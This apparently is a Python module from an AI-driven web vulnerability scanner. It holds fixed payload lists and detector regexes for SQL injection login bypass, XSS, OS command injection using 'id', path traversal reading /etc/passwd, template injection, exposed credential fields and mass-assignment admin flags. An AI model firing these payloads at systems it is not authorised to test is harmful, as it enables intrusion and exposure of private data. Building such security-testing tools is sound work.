"""Curated payload libraries + success detectors. The playbook tries these
deterministically so the model never has to invent a payload (the reliability
fix for a small model). Verification is still done independently by the validator."""
import re

AUTH = ["' OR 1=1--", "' OR '1'='1'--", "' OR 1=1#", "admin'--", "') OR ('1'='1'--"]
SQLI = ["'", "1'", "1' OR '1'='1'--", "1' AND '1'='2", "1' UNION SELECT NULL--", "1');--"]
XSS = ["<script>alert(1)</script>", "<iframe src=javascript:alert(1)>",
       "\"><script>alert(1)</script>", "<img src=x onerror=alert(1)>"]

# os command injection — payloads append a command whose output is unmistakable
CMD = ["; id", "| id", "`id`", "$(id)", "& id", "%0aid", "; uname -a"]

# path traversal / local file inclusion — try to read /etc/passwd
LFI = ["../../../../../../etc/passwd", "../../../../etc/passwd",
       "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd", "/etc/passwd",
       "....//....//....//....//etc/passwd"]

# server-side template injection — a distinctive product so "evaluated" is obvious
SSTI = ["{{1337*31337}}", "${1337*31337}", "<%= 1337*31337 %>", "#{1337*31337}", "*{1337*31337}"]

_JWT = re.compile(r"eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+")
_SQLERR = re.compile(r"(SQLITE_ERROR|incomplete input|unrecognized token|SQL syntax|"
                     r"SQLSTATE|sqlite3\.\w+Error|near \"[^\"]*\": syntax error)", re.I)
_CMD_RE = re.compile(r"uid=\d+\([^)]+\)\s+gid=\d+")   # output of `id`
_LFI_RE = re.compile(r"root:.*?:0:0:")                # /etc/passwd signature
_SSTI_RESULT = "41890969"                            # 1337 * 31337

def has_jwt(s):
    return bool(_JWT.search(s or ""))

def has_sqlerror(s):
    return bool(_SQLERR.search(s or ""))

def reflected(payload, s):
    return payload in (s or "")

def cmd_exec(s):
    return bool(_CMD_RE.search(s or ""))

def lfi_read(s):
    return bool(_LFI_RE.search(s or ""))

def ssti_eval(payload, s):
    s = s or ""
    # the arithmetic result must be present AND not merely the raw payload reflected
    return _SSTI_RESULT in s and payload not in s


# ---- data exposure --------------------------------------------------------
# credential/PII field names that should never appear in a normal API response
_SENSITIVE_KEYS = ("password", "passwd", "pwd", "pass_hash", "password_hash",
                    "hash", "ssn", "creditcard", "credit_card", "card_number", "cvv")
_SENS_RE = re.compile(r'"(?:' + "|".join(_SENSITIVE_KEYS) + r')"\s*:\s*"?[^",}\s]', re.I)

def data_exposure(s):
    """Count credential/PII fields present in a response body (0 = none)."""
    return len(_SENS_RE.findall(s or ""))


# ---- mass assignment ------------------------------------------------------
# privileged fields an attacker injects into a create/update body
MASS_FIELDS = {"admin": True, "role": "admin", "isAdmin": True, "is_admin": True,
               "is_staff": True, "verified": True, "email_verified": True}

